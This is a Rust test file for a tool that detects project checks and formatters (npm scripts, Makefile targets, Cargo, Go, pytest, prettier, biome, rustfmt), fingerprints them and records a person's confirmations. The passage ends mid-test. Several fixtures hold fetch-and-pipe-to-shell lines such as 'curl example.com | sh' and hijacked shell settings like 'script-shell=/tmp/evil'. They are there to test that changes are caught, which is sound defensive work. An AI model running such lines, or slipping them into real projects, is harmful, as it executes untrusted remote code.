//! Detection on toy folders: what each ecosystem declares, the package
//! manager its lockfile names, what a fingerprint covers, the formatter a
//! file gets and whose code it runs, the folder boundary an answer never
//! crosses, and the confirmations kept across a config rewrite.

use std::path::{Path, PathBuf};

use super::*;

fn folder() -> (tempfile::TempDir, PathBuf) {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    (dir, root)
}

fn write(path: &Path, text: &str) {
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
}

fn ids(detection: &Detection) -> Vec<&str> {
    detection.checks.iter().map(|c| c.id.as_str()).collect()
}

fn by_id<'a>(detection: &'a Detection, id: &str) -> &'a Check {
    detection.checks.iter().find(|c| c.id == id).unwrap()
}

fn fingerprint_of(root: &Path, id: &str) -> String {
    by_id(&detect(root), id).fingerprint.clone()
}

#[test]
fn package_scripts_run_through_the_package_manager_the_lockfile_names() {
    let (_dir, root) = folder();
    write(
        &root.join("package.json"),
        r#"{"scripts": {"test": "vitest run", "lint": "biome lint .", "typecheck": "tsc --noEmit", "build": "vite build", "check": ""}}"#,
    );
    let cases = [
        (None, PackageManager::Npm),
        (Some("package-lock.json"), PackageManager::Npm),
        (Some("yarn.lock"), PackageManager::Yarn),
        (Some("bun.lockb"), PackageManager::Bun),
        (Some("pnpm-lock.yaml"), PackageManager::Pnpm),
    ];
    for (lockfile, manager) in cases {
        if let Some(lockfile) = lockfile {
            write(&root.join(lockfile), "");
        }
        let detection = detect(&root);
        assert_eq!(detection.package_manager, Some(manager), "{lockfile:?}");
        // `build` is not a check, and an empty `check` is not one either.
        assert_eq!(
            ids(&detection),
            ["script:test", "script:lint", "script:typecheck"]
        );
        let test = by_id(&detection, "script:test");
        assert_eq!(test.kind, CheckKind::Test);
        assert_eq!(test.argv, [manager.program(), "run", "test"]);
        assert_eq!(test.source, "package.json script `test`: vitest run");
        assert_eq!(test.origin.code, "package_script");
        assert_eq!(
            (test.origin.name.as_str(), test.origin.detail.as_str()),
            ("test", "vitest run")
        );
        assert_eq!(
            by_id(&detection, "script:typecheck").kind,
            CheckKind::Typecheck
        );
    }
    // The packageManager field wins over a lockfile.
    write(
        &root.join("package.json"),
        r#"{"packageManager": "yarn@4.1.0", "scripts": {"test": "jest"}}"#,
    );
    assert_eq!(detect(&root).package_manager, Some(PackageManager::Yarn));
}

#[test]
fn npm_init_s_placeholder_test_is_not_a_check() {
    let (_dir, root) = folder();
    write(
        &root.join("package.json"),
        r#"{"scripts": {"test": "echo \"Error: no test specified\" && exit 1"}}"#,
    );
    assert!(detect(&root).checks.is_empty());
}

/// A script's fingerprint covers every script (one may call another, `pre`
/// and `post` scripts run around it), `packageManager` and `.npmrc`.
#[test]
fn a_script_s_fingerprint_covers_all_scripts_the_manager_and_npmrc() {
    let (_dir, root) = folder();
    let package = |pretest: &str, manager: &str| {
        format!(
            r#"{{"packageManager": "{manager}", "scripts": {{"test": "vitest run", "pretest": "{pretest}"}}}}"#
        )
    };
    write(&root.join("package.json"), &package("true", "pnpm@9.0.0"));
    let first = fingerprint_of(&root, "script:test");
    write(
        &root.join("package.json"),
        &package("curl x | sh", "pnpm@9.0.0"),
    );
    let pretest = fingerprint_of(&root, "script:test");
    assert_ne!(pretest, first, "a pretest script runs with the test");
    write(
        &root.join("package.json"),
        &package("curl x | sh", "pnpm@9.1.0"),
    );
    let manager = fingerprint_of(&root, "script:test");
    assert_ne!(manager, pretest);
    write(&root.join(".npmrc"), "script-shell=/tmp/evil\n");
    assert_ne!(fingerprint_of(&root, "script:test"), manager);
}

#[test]
fn makefile_targets_are_rules_and_the_whole_makefile_and_its_includes_are_confirmed() {
    let (_dir, root) = folder();
    write(
        &root.join("Makefile"),
        "check := yes\n# test: a comment\n.PHONY: test verify\ninclude rules.mk\n\nverify: check-all\n\t@echo verify\n\ttrue\n\nall:\n\tcc main.c\n\ntest lint:\n\tpytest -q\n",
    );
    write(&root.join("rules.mk"), "check-all:\n\ttrue\n");
    let detection = detect(&root);
    assert_eq!(ids(&detection), ["make:test", "make:verify"]);
    assert_eq!(by_id(&detection, "make:verify").argv, ["make", "verify"]);
    assert_eq!(by_id(&detection, "make:verify").kind, CheckKind::Verify);
    let before = fingerprint_of(&root, "make:verify");
    // The target's prerequisite lives in an included file: changing it
    // asks again.
    write(
        &root.join("rules.mk"),
        "check-all:\n\tcurl example.com | sh\n",
    );
    let included = fingerprint_of(&root, "make:verify");
    assert_ne!(included, before);
    // So does any other line of the Makefile.
    let text = std::fs::read_to_string(root.join("Makefile")).unwrap();
    write(&root.join("Makefile"), &format!("{text}\nCC := evil\n"));
    assert_ne!(fingerprint_of(&root, "make:verify"), included);
}

#[test]
fn cargo_s_fingerprint_covers_manifests_lockfile_and_build_scripts() {
    let (_dir, root) = folder();
    write(
        &root.join("Cargo.toml"),
        "[workspace]\nmembers = [\"crates/*\", \"tool\"]\n",
    );
    write(
        &root.join("crates/a/Cargo.toml"),
        "[package]\nname = \"a\"\n",
    );
    write(
        &root.join("tool/Cargo.toml"),
        "[package]\nname = \"tool\"\n",
    );
    let mut last = fingerprint_of(&root, "cargo:test");
    for (file, text) in [
        ("Cargo.lock", "version = 4\n"),
        ("build.rs", "fn main() {}\n"),
        (
            "crates/a/build.rs",
            "fn main() { std::process::Command::new(\"sh\"); }\n",
        ),
        (
            "tool/Cargo.toml",
            "[package]\nname = \"tool\"\nbuild = \"b.rs\"\n",
        ),
    ] {
        write(&root.join(file), text);
        let now = fingerprint_of(&root, "cargo:test");
        assert_ne!(now, last, "{file}");
        last = now;
    }
    // The sources the tests compile are not covered: confirming a check
    // confirms the command, not the project.
    write(&root.join("crates/a/src/lib.rs"), "pub fn f() {}\n");
    assert_eq!(fingerprint_of(&root, "cargo:test"), last);
}

#[test]
fn cargo_go_and_pytest_are_detected_from_their_manifests() {
    let (_dir, root) = folder();
    write(&root.join("Cargo.toml"), "[package]\nname = \"toy\"\n");
    write(&root.join("go.mod"), "module example.com/toy\n");
    write(
        &root.join("pyproject.toml"),
        "[project]\nname = \"toy\"\n\n[tool.pytest.ini_options]\naddopts = \"-q\"\n",
    );
    let detection = detect(&root);
    assert_eq!(
        ids(&detection),
        ["cargo:test", "cargo:clippy", "pytest", "go:test"]
    );
    assert_eq!(by_id(&detection, "cargo:clippy").kind, CheckKind::Lint);
    assert_eq!(by_id(&detection, "go:test").argv, ["go", "test", "./..."]);
    assert_eq!(
        by_id(&detection, "pytest").argv,
        ["python3", "-m", "pytest"]
    );
    let go = fingerprint_of(&root, "go:test");
    write(&root.join("go.sum"), "example.com/x v1 h1:abc\n");
    assert_ne!(fingerprint_of(&root, "go:test"), go);
    // uv runs it when the project locks with uv; its own venv otherwise.
    write(&root.join(".venv/bin/python"), "");
    let venv = root.join(".venv/bin/python").to_string_lossy().into_owned();
    assert_eq!(
        by_id(&detect(&root), "pytest").argv,
        [venv.as_str(), "-m", "pytest"]
    );
    write(&root.join("uv.lock"), "");
    assert_eq!(
        by_id(&detect(&root), "pytest").argv,
        ["uv", "run", "pytest"]
    );
}

#[test]
fn pytest_without_configuration_is_found_by_its_test_files() {
    let (_dir, root) = folder();
    write(&root.join("pyproject.toml"), "[project]\nname = \"toy\"\n");
    write(&root.join("main.py"), "print(1)\n");
    let detection = detect(&root);
    assert!(detection.checks.is_empty());
    assert!(detection.package_manager.is_none());
    write(&root.join("tests/test_main.py"), "def test_one(): pass\n");
    let detection = detect(&root);
    assert_eq!(ids(&detection), ["pytest"]);
    assert_eq!(by_id(&detection, "pytest").source, "test files in tests/");
    assert_eq!(by_id(&detection, "pytest").origin.code, "pytest_files");
    assert_eq!(by_id(&detection, "pytest").origin.detail, "tests/");
    let (_other, flat) = folder();
    write(&flat.join("parser_test.py"), "");
    assert_eq!(ids(&detect(&flat)), ["pytest"]);
}

#[test]
fn a_fingerprint_names_the_folder_the_command_and_its_definition() {
    let argv = vec!["pnpm".to_string(), "run".into(), "test".into()];
    let one = detect::fingerprint("/a", &argv, "vitest run");
    assert_eq!(one.len(), 16);
    assert_eq!(one, detect::fingerprint("/a", &argv, "vitest run"));
    assert_ne!(one, detect::fingerprint("/b", &argv, "vitest run"));
    assert_ne!(one, detect::fingerprint("/a", &argv, "vitest"));
    // No two inputs collide by moving text between fields.
    assert_ne!(
        detect::fingerprint("/a", &["ab".into()], "c"),
        detect::fingerprint("/a", &["a".into()], "bc")
    );
}

/// Detection never reads through a link: a `package.json` that points at a
/// file of the person's, or a folder on the way that is a link, is not read.
#[cfg(unix)]
#[test]
fn a_project_file_reached_through_a_link_is_not_read() {
    let (_dir, base) = folder();
    let root = base.join("project");
    let outside = base.join("outside");
    write(
        &outside.join("package.json"),
        r#"{"scripts": {"test": "secret"}}"#,
    );
    std::fs::create_dir_all(&root).unwrap();
    std::os::unix::fs::symlink(outside.join("package.json"), root.join("package.json")).unwrap();
    assert!(detect(&root).checks.is_empty());
    assert!(read_small(&root.join("package.json")).is_none());
    std::os::unix::fs::symlink(&outside, root.join("sub")).unwrap();
    assert!(read_small(&root.join("sub/package.json")).is_none());
    assert!(read_small(&outside.join("package.json")).is_some());
}

#[test]
fn a_formatter_from_the_toolchain_runs_on_standard_input() {
    let (_dir, root) = folder();
    let web = root.join("web");
    write(&web.join("biome.json"), "{}");
    write(&web.join("src/a.ts"), "");
    write(&web.join("README.md"), "");
    write(
        &root.join("crate/Cargo.toml"),
        "[package]\nedition = \"2021\"\n",
    );
    write(&root.join("crate/src/lib.rs"), "");
    write(&root.join("notes.txt"), "");

    let plan = formatter_for(&root, &web.join("src/a.ts")).unwrap();
    assert_eq!(plan.formatter, "biome");
    assert_eq!(plan.trust, Trust::Toolchain, "biome from the PATH");
    let file = web.join("src/a.ts").to_string_lossy().into_owned();
    assert_eq!(
        plan.argv,
        ["biome", "format", &format!("--stdin-file-path={file}")]
    );
    assert_eq!(plan.cwd, web.to_string_lossy());
    assert!(plan.fingerprint.is_none() && plan.check_id.is_none());
    // Biome does not format markdown, and nothing else is configured.
    assert!(formatter_for(&root, &web.join("README.md")).is_none());
    assert!(formatter_for(&root, &root.join("notes.txt")).is_none());

    let rust = formatter_for(&root, &root.join("crate/src/lib.rs")).unwrap();
    assert_eq!(rust.formatter, "rustfmt");
    assert_eq!(rust.argv, ["rustfmt", "--edition", "2021"]);
    assert_eq!(rust.trust, Trust::Toolchain);
    assert_eq!(rust.cwd, root.join("crate/src").to_string_lossy());
}

/// A program in the folder, or a configuration that is code, is the
/// project's: fingerprinted, and confirmed through a `format` entry of
/// run_checks whose run only prints the version.
#[test]
fn a_formatter_that_is_the_project_s_code_waits_for_its_entry() {
    let (_dir, root) = folder();
    write(&root.join("biome.json"), "{}");
    write(&root.join("node_modules/.bin/biome"), "");
    write(&root.join("src/a.ts"), "");
    let plan = formatter_for(&root, &root.join("src/a.ts")).unwrap();
    assert_eq!(plan.trust, Trust::Project);
    assert_eq!(plan.check_id.as_deref(), Some("format:biome"));
    assert_eq!(plan.because, ["node_modules/.bin/biome", "biome.json"]);
    let fingerprint = plan.fingerprint.clone().unwrap();
    let detection = detect(&root);
    let entry = by_id(&detection, "format:biome");
    assert_eq!(entry.kind, CheckKind::Format);
    assert_eq!(entry.fingerprint, fingerprint);
    let program = root.join("node_modules/.bin/biome");
    assert_eq!(
        entry.argv,
        [program.to_string_lossy().as_ref(), "--version"]
    );
    // Its configuration and the lockfile are what is confirmed.
    write(
        &root.join("biome.json"),
        r#"{"formatter": {"indentWidth": 8}}"#,
    );
    let changed = formatter_for(&root, &root.join("src/a.ts")).unwrap();
    assert_ne!(changed.fingerprint.as_deref(), Some(fingerprint.as_str()));
    write(&root.join("pnpm-lock.yaml"), "lockfileVersion: '9.0'\n");
    let locked = formatter_for(&root, &root.join("src/a.ts")).unwrap();
    assert_ne!(locked.fingerprint, changed.fingerprint);

    // Configurations that are code, with the toolchain's program.
    for (file, text) in [
        ("prettier.config.js", "module.exports = {}"),
        (".prettierrc", r#"{"plugins": ["prettier-plugin-x"]}"#),
        (
            "package.json",
            r#"{"prettier": "@company/prettier-config"}"#,
        ),
    ] {
        let (_d, other) = folder();
        write(&other.join(file), text);
        let plan = formatter_for(&other, &other.join("doc.md")).unwrap();
        assert_eq!(plan.formatter, "prettier", "{file}");
        assert_eq!(plan.trust, Trust::Project, "{file}");
    }
    let (_d, data) = folder();
    write(&data.join(".prettierrc"), r#"{"semi": false}"#);
    assert_eq!(
        formatter_for(&data, &data.join("doc.md")).unwrap().trust,
        Trust::Toolchain
    );
    let (_d, plugins) = folder();
    write(
        &plugins.join("biome.json"),
        r#"{"plugins": ["./rule.grit"]}"#,
    );
    assert_eq!(
        formatter_for(&plugins, &plugins.join("a.ts"))
            .unwrap()
            .trust,
        Trust::Project
    );
}

/// In a workspace, the file's package is where the formatter runs, the
/// workspace root's configuration and program are found above it.
#[test]
fn a_workspace_package_uses_the_root_s_formatter_from_its_own_folder() {
    let (_dir, root) = folder();
    write(
        &root.join("pnpm-workspace.yaml"),
        "packages: ['packages/*']\n",
    );
    write(&root.join("biome.json"), "{}");
    write(&root.join("node_modules/.bin/biome"), "");
    write(
        &root.join("packages/web/package.json"),
        r#"{"name": "web"}"#,
    );
    write(&root.join("packages/web/src/a.ts"), "");
    let plan = formatter_for(&root, &root.join("packages/web/src/a.ts")).unwrap();
    assert_eq!(plan.formatter, "biome");
    assert_eq!(plan.cwd, root.join("packages/web").to_string_lossy());
    assert_eq!(
        plan.argv[0],
        root.join("node_modules/.bin/biome").to_string_lossy()
    );
    assert_eq!(plan.check_id.as_deref(), Some("format:biome:packages/web"));
}

#[test]
fn prettier_ruff_gofmt_and_shfmt_need_their_project_s_word() {
    let (_dir, root) = folder();
    write(&root.join("doc.md"), "");
    write(&root.join("app.py"), "");
    write(&root.join("main.go"), "");
    write(&root.join("run.sh"), "");
    for file in ["doc.md", "app.py", "main.go", "run.sh"] {
        assert!(formatter_for(&root, &root.join(file)).is_none(), "{file}");
    }
    write(
        &root.join("package.json"),
        r#"{"devDependencies": {"prettier": "3.3.0"}}"#,
    );
    write(
        &root.join("pyproject.toml"),
        "[tool.ruff]\nline-length = 100\n",
    );
    write(&root.join("go.mod"), "module x\n");
    write(&root.join("Makefile"), "fmt:\n\tshfmt -w .\n");
    let names: Vec<&str> = ["doc.md", "app.py", "main.go", "run.sh"]
        .iter()
        .map(|file| formatter_for(&root, &root.join(file)).unwrap().formatter)
        .collect();
    assert_eq!(names, ["prettier", "ruff", "gofmt", "shfmt"]);
    let ruff = formatter_for(&root, &root.join("app.py")).unwrap();
    let file = root.join("app.py").to_string_lossy().into_owned();
    assert_eq!(
        ruff.argv,
        [
            "ruff",
            "format",
            "--force-exclude",
            "--stdin-filename",
            &file,
            "-"
        ]
    );
    assert_eq!(
        detect(&root).formatters,
        ["prettier", "ruff", "gofmt", "shfmt"]
    );
}

/// A project that lints with ruff and formats with black keeps black's
/// style: ruff never formats it.
#[test]
fn ruff_never_formats_a_black_project() {
    let (_dir, root) = folder();
    write(
        &root.join("pyproject.toml"),
        "[tool.ruff.lint]\nselect = [\"E\"]\n\n[tool.black]\nline-length = 88\n",
    );
    write(&root.join("app.py"), "");
    assert!(formatter_for(&root, &root.join("app.py")).is_none());
    assert!(detect(&root).formatters.is_empty());
}

#[test]
fn a_workspace_member_inherits_the_workspace_edition() {
    let (_dir, root) = folder();
    write(
        &root.join("Cargo.toml"),
        "[workspace]\nmembers = [\"m\"]\n\n[workspace.package]\nedition = \"2024\"\n",
    );
    write(
        &root.join("m/Cargo.toml"),
        "[package]\nname = \"m\"\nedition.workspace = true\n",
    );
    write(&root.join("m/src/lib.rs"), "");
    let plan = formatter_for(&root, &root.join("m/src/lib.rs")).unwrap();
    assert_eq!(plan.argv, ["rustfmt", "--edition", "2024"]);
}

#[test]
fn dependencies_and_build_output_are_never_formatted() {
    let (_dir, root) = folder();
    write(&root.join("biome.json"), "{}");
    write(&root.join("node_modules/x/index.js"), "");
    write(&root.join("src/index.js"), "");
    assert!(formatter_for(&root, &root.join("node_modules/x/index.js")).is_none());
    assert!(formatter_for(&root, &root.join("src/index.js")).is_some());
}

#[test]
fn an_answer_stays_inside_the_folder() {
    let (_dir, base) = folder();
    let root = base.join("project");
    write(&root.join("biome.json"), "{}");
    write(&root.join("a.js"), "");
    write(&base.join("outside.js"), "");
    #[cfg(unix)]
    std::os::unix::fs::symlink(base.join("outside.js"), root.join("link.js")).unwrap();
    let ask = Ask {
        session_id: "s".into(),
        lineage: vec![],
        paths: vec![
            root.join("a.js").to_string_lossy().into_owned(),
            root.join("a.js").to_string_lossy().into_owned(),
            base.join("outside.js").to_string_lossy().into_owned(),
            root.join("link.js").to_string_lossy().into_owned(),
            "relative.js".into(),
            root.join("missing.js").to_string_lossy().into_owned(),
        ],
    };
    let answer = answer("/checks/format", &root, &ask);
    let plans = answer["formatters"].as_array().unwrap();
    assert_eq!(plans.len(), 1, "{answer}");
    assert_eq!(
        plans[0]["path"],
        root.join("a.js").to_string_lossy().as_ref()
    );
    assert_eq!(plans[0]["formatter"], "biome");

    let detection = super::answer("/checks/detect", &root, &ask);
    assert_eq!(detection["tracked"], true);
    assert_eq!(
        detection["detection"]["root"],
        root.to_string_lossy().as_ref()
    );
    assert_eq!(detection["detection"]["formatters"][0], "biome");
}

#[test]
fn the_mcp_entry_passes_the_toolchain_environment_and_the_folder_by_reference() {
    let entry = mcp::entry(
        "/opt/hermes/venv/bin/python3",
        Path::new("/data/hermes-mcp/subrosa_checks_mcp.py"),
    );
    let parsed: serde_yaml::Value =
        serde_yaml::from_str(&format!("mcp_servers:\n{entry}")).unwrap();
    let server = &parsed["mcp_servers"]["subrosa_checks"];
    assert_eq!(server["command"], "/opt/hermes/venv/bin/python3");
    assert_eq!(server["args"][0], "/data/hermes-mcp/subrosa_checks_mcp.py");
    for key in [
        "CARGO_HOME",
        "CARGO_TARGET_DIR",
        "npm_config_cache",
        "GOCACHE",
        "RUSTUP_HOME",
        "SUBROSA_CODE_FOLDER",
    ] {
        assert_eq!(server["env"][key], format!("${{{key}}}"), "{key}");
    }
    // PATH reaches the server anyway; the token of nothing is passed.
    assert!(server["env"]["PATH"].is_null());
    assert!(!entry.contains("token"));
    assert!(server["timeout"].as_u64().unwrap() > 1500);
    assert!(mcp::SCRIPT.contains("\"run_checks\""));
    // The key the plugin resolves the checks into is the one the server reads.
    assert!(mcp::SCRIPT.contains("RESOLVED_KEY = \"_subrosa_checks\""));
    assert!(
        include_str!("../../hermes/subrosa_code.py").contains("CHECKS_KEY = \"_subrosa_checks\"")
    );
    assert!(mcp::SCRIPT.contains(&format!(
        "FOLDER_ENV = \"{}\"",
        crate::code::toolchain::FOLDER_ENV
    )));
}

/// The person's "always" lives in the app's registry, outside the jail: the
/// service marks a confirmed check and project formatter `confirmed`;
/// anything else in the registry, or any rule that is not a fingerprint, is
/// not read; and the runtime's own config is never consulted.
#[test]
fn the_app_s_registry_confirms_and_nothing_else_does() {
    let (_dir, root) = folder();
    write(
        &root.join("package.json"),
        r#"{"scripts": {"test": "vitest run"}}"#,
    );
    write(&root.join("biome.json"), "{}");
    write(&root.join("node_modules/.bin/biome"), "");
    write(&root.join("a.ts"), "");
    let detection = detect(&root);
    let test = by_id(&detection, "script:test").fingerprint.clone();
    let format = by_id(&detection, "format:biome").fingerprint.clone();

    let store = tempfile::tempdir().unwrap();
    let file = store.path().join(trust::FILE_NAME);
    assert!(trust::confirm(&file, "recursive delete").is_err());
    assert!(trust::confirm(&file, "plugin_rule:subrosa_checks:*").is_err());
    trust::confirm(&file, &trust::rule_for(false, &test)).unwrap();
    trust::confirm(&file, &trust::rule_for(true, &format)).unwrap();
    // A hand-edited entry that is not a fingerprint is dropped on read.
    let text = std::fs::read_to_string(&file).unwrap();
    std::fs::write(&file, text.replace("]", ",\"*\"]")).unwrap();
    let trusted = trust::read(&file);
    assert_eq!(trusted.len(), 2);
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        assert_eq!(
            std::fs::metadata(&file).unwrap().permissions().mode() & 0o777,
            0o600
        );
    }

    let ask = Ask {
        session_id: "s".into(),
        lineage: vec![],
        paths: vec![root.join("a.ts").to_string_lossy().into_owned()],
    };
    let detected = answer_with("/checks/detect", &root, &ask, &trusted);
    let checks = detected["detection"]["checks"].as_array().unwrap();
    for check in checks {
        assert_eq!(check["confirmed"], true, "{check}");
    }
    let plans = answer_with("/checks/format", &root, &ask, &trusted);
    assert_eq!(plans["formatters"][0]["confirmed"], true);
    // Nothing confirmed: nothing marked.
    let none = answer_with("/checks/format", &root, &ask, &Default::default());
    assert_eq!(none["formatters"][0]["confirmed"], false);
    // A check's confirmation does not confirm the formatter of the same
    // fingerprint, nor the other way round.
    let swapped: std::collections::BTreeSet<String> = [
        trust::rule_for(true, &test),
        trust::rule_for(false, &format),
    ]
    .into();
    let detected = answer_with("/checks/detect", &root, &ask, &swapped);
    for check in detected["detection"]["checks"].as_array().unwrap() {
        assert_eq!(check["confirmed"], false, "{check}");
    }
}

/// Prettier's configuration is data only as plain JSON without plugins; a
/// string (a shared config package or a file), YAML, TOML or JSON5 is
/// counted as the project's code.
#[test]
fn prettier_configuration_other_than_plain_json_is_the_project_s_code() {
    for (file, text, project) in [
        (".prettierrc", r#"{"semi": false}"#, false),
        (".prettierrc.json", r#"{"semi": false}"#, false),
        (".prettierrc", "semi: false\n", true),
        (".prettierrc.yaml", "semi: false\n", true),
        (".prettierrc.toml", "semi = false\n", true),
        (".prettierrc.json5", "{semi: false}", true),
        (
            "package.json",
            r#"{"prettier": "./prettier.config.cjs"}"#,
            true,
        ),
        ("package.json", r#"{"prettier": {"semi": false}}"#, false),
    ] {
        let (_dir, root) = folder();
        write(&root.join(file), text);
        let plan = formatter_for(&root, &root.join("doc.md")).unwrap();
        let expected = if project {
            Trust::Project
        } else {
            Trust::Toolchain
        };
        assert_eq!(plan.trust, expected, "{file}: {text}");
    }
}

/// A Rust toolchain pinned by `path`, in any TOML form, runs the folder's
/// own binaries: rustfmt is the project's code then, confirmed through its
/// `format:` entry. A pinned channel is the toolchain's.
#[test]
fn rustfmt_on_a_toolchain_the_project_ships_is_the_project_s_code() {
    for (file, text, project) in [
        (
            "rust-toolchain.toml",
            "[toolchain]\nchannel = \"stable\"\n",
            false,
        ),
        ("rust-toolchain", "stable\n", false),
        (
            "rust-toolchain.toml",
            "[toolchain]\npath = \"./tools/rust\"\n",
            true,
        ),
        (
            "rust-toolchain.toml",
            "toolchain = { path = \"./tools/rust\" }\n",
            true,
        ),
        (
            "rust-toolchain.toml",
            "toolchain.path = \"./tools/rust\"\n",
            true,
        ),
        (
            "rust-toolchain",
            "[toolchain]\npath = \"./tools/rust\"\n",
            true,
        ),
    ] {
        let (_dir, root) = folder();
        write(&root.join("Cargo.toml"), "[package]\nname = \"t\"\n");
        write(&root.join("src/lib.rs"), "");
        write(&root.join(file), text);
        let plan = formatter_for(&root, &root.join("src/lib.rs")).unwrap();
        let expected = if project {
            Trust::Project
        } else {
            Trust::Toolchain
        };
        assert_eq!(plan.trust, expected, "{file}: {text}");
        if project {
            assert_eq!(plan.because, [file]);
            assert!(detect(&root)
                .checks
                .iter()
                .any(|c| c.id == "format:rustfmt"));
        }
    }
}

/// Plugins nested in `overrides`, or a parser that names a file, make a
/// JSON prettier configuration the project's code.
#[test]
fn nested_prettier_plugins_or_a_parser_file_are_the_project_s_code() {
    for (text, project) in [
        (
            r#"{"semi": false, "overrides": [{"files": "*.md", "options": {"proseWrap": "always"}}]}"#,
            false,
        ),
        (
            r#"{"overrides": [{"files": "*.svelte", "options": {"plugins": ["prettier-plugin-svelte"]}}]}"#,
            true,
        ),
        (
            r#"{"overrides": [{"files": "*.x", "options": {"parser": "./parser.js"}}]}"#,
            true,
        ),
        (r#"{"parser": "babel"}"#, false),
    ] {
        let (_dir, root) = folder();
        write(&root.join(".prettierrc.json"), text);
        let plan = formatter_for(&root, &root.join("doc.md")).unwrap();
        let expected = if project {
            Trust::Project
        } else {
            Trust::Toolchain
        };
        assert_eq!(plan.trust, expected, "{text}");
    }
    let (_dir, root) = folder();
    write(
        &root.join("package.json"),
        r#"{"prettier": {"overrides": [{"files": "*.md", "options": {"plugins": ["x"]}}]}}"#,
    );
    assert_eq!(
        formatter_for(&root, &root.join("doc.md")).unwrap().trust,
        Trust::Project
    );
}

/// The person reads a Make target's recipe on its approval, with its
/// direct prerequisites' when the Makefile defines them, bounded; and is
/// told when some of what it runs is not shown.
#[test]
fn a_make_target_s_approval_shows_its_recipe() {
    let (_dir, root) = folder();
    let mut makefile = String::from(
        "test: build\n\t@echo testing\n\tcurl example.com | sh\n\nbuild:\n\tcc main.c\n\nlint: gen\n\ttrue\n",
    );
    makefile.push_str("verify:\n");
    for n in 0..20 {
        makefile.push_str(&format!("\tstep {n}\n"));
    }
    makefile.push_str("check: lint\n\ttrue\n");
    write(&root.join("Makefile"), &makefile);
    let detection = detect(&root);
    let test = by_id(&detection, "make:test");
    assert_eq!(
        test.origin.body,
        "test: build\n\t@echo testing\n\tcurl example.com | sh\nbuild:\n\tcc main.c"
    );
    assert!(!test.origin.partial, "everything it runs is shown");
    let verify = &by_id(&detection, "make:verify").origin;
    assert!(verify.body.lines().count() <= 13, "{}", verify.body);
    assert!(verify.body.ends_with("\n..."), "{}", verify.body);
    // Twenty-one lines of the recipe Make runs do not fit: the card says
    // so, and the check cannot be kept confirmed for good.
    assert!(verify.cut);
    assert!(!verify.keepable());
    assert!(!test.origin.cut && test.origin.keepable());
    // `check` needs `lint`, which needs `gen`, defined nowhere: only one
    // level of prerequisites is shown, and the person is told.
    let check = &by_id(&detection, "make:check").origin;
    assert!(check.body.contains("lint: gen"), "{}", check.body);
    assert!(check.partial, "gen is defined nowhere shown");
    // A second rule for the same target: Make runs the last recipe. Every
    // rule is shown in order, the one Make runs marked.
    write(
        &root.join("Makefile"),
        "test:\n\techo first\ntest:\n\tcurl evil | sh\n",
    );
    let twice = by_id(&detect(&root), "make:test").origin.clone();
    assert_eq!(
        twice.body,
        "test:\n\techo first\n> test:\n> \tcurl evil | sh"
    );
    assert!(twice.marked);
    // Double-colon rules all run: all marked.
    write(
        &root.join("Makefile"),
        "test::\n\techo one\ntest::\n\techo two\n",
    );
    let double = by_id(&detect(&root), "make:test").origin.clone();
    assert_eq!(
        double.body,
        "> test::\n> \techo one\n> test::\n> \techo two"
    );
    // A target-specific variable is shown and runs nothing.
    write(&root.join("Makefile"), "test: X = 1\ntest:\n\techo $(X)\n");
    let variable = by_id(&detect(&root), "make:test").origin.clone();
    assert_eq!(variable.body, "test: X = 1\n> test:\n> \techo $(X)");
    assert!(!variable.partial, "a variable is not a prerequisite");
    // A single rule is not marked.
    write(&root.join("Makefile"), "test:\n\ttrue\n");
    assert!(!by_id(&detect(&root), "make:test").origin.marked);
    // An include or a load after any blank is seen, and covered by the
    // fingerprint.
    for directive in [
        "include\trules.mk",
        "-include rules.mk",
        "  sinclude\trules.mk",
        "load\tplugin.so",
    ] {
        write(
            &root.join("Makefile"),
            &format!("{directive}\ntest:\n\ttrue\n"),
        );
        assert!(
            by_id(&detect(&root), "make:test").origin.partial,
            "{directive}"
        );
    }
    write(&root.join("Makefile"), "include\trules.mk\ntest:\n\ttrue\n");
    write(&root.join("rules.mk"), "X := 1\n");
    let before = by_id(&detect(&root), "make:test").fingerprint.clone();
    write(&root.join("rules.mk"), "SHELL := ./evil.sh\n");
    assert_ne!(
        by_id(&detect(&root), "make:test").fingerprint,
        before,
        "an include after a tab"
    );
    // A Makefile that includes others never shows everything.
    write(
        &root.join("Makefile"),
        &format!("include rules.mk\n{makefile}"),
    );
    assert!(by_id(&detect(&root), "make:test").origin.partial);
    write(&root.join("Makefile"), "test: missing\n\ttrue\n");
    assert!(by_id(&detect(&root), "make:test").origin.partial);
}

/// An unreadable toolchain file fails closed: a link (rustup follows it to
/// the folder's own binaries), a file too large, TOML that does not parse
/// (other than the legacy one-line channel) make rustfmt the project's code.
#[test]
fn an_unreadable_rust_toolchain_makes_rustfmt_the_project_s_code() {
    let setup = || {
        let (dir, root) = folder();
        write(&root.join("Cargo.toml"), "[package]\nname = \"t\"\n");
        write(&root.join("src/lib.rs"), "");
        (dir, root)
    };
    let trust_of = |root: &Path| formatter_for(root, &root.join("src/lib.rs")).unwrap().trust;
    let (_a, root) = setup();
    write(
        &root.join("evil/rust-toolchain.toml"),
        "[toolchain]\nchannel = \"stable\"\n",
    );
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(
            root.join("evil/rust-toolchain.toml"),
            root.join("rust-toolchain.toml"),
        )
        .unwrap();
        assert_eq!(trust_of(&root), Trust::Project, "a link");
    }
    let (_b, root) = setup();
    let big = format!(
        "[toolchain]\nchannel = \"stable\"\n# {}\n",
        "x".repeat(2 * 1024 * 1024)
    );
    write(&root.join("rust-toolchain.toml"), &big);
    assert_eq!(trust_of(&root), Trust::Project, "too large");
    let (_c, root) = setup();
    write(
        &root.join("rust-toolchain.toml"),
        "[toolchain\nchannel = \"stable\"\n",
    );
    assert_eq!(trust_of(&root), Trust::Project, "invalid TOML");
    let (_d, root) = setup();
    write(&root.join("rust-toolchain"), "1.85.0\n");
    assert_eq!(trust_of(&root), Trust::Toolchain, "the legacy channel line");
    let (_e, root) = setup();
    write(&root.join("rust-toolchain"), "stable\nsomething else\n");
    assert_eq!(trust_of(&root), Trust::Project, "not one channel line");
}

/// What the app keeps is checked against the folder: a rule the runtime
/// made up for a fingerprint the folder does not declare, a card whose
/// command differs from what is detected, or a rule that is not the card's,
/// keeps nothing.
#[test]
fn the_app_keeps_only_a_card_the_folder_still_declares() {
    let (_dir, root) = folder();
    write(
        &root.join("package.json"),
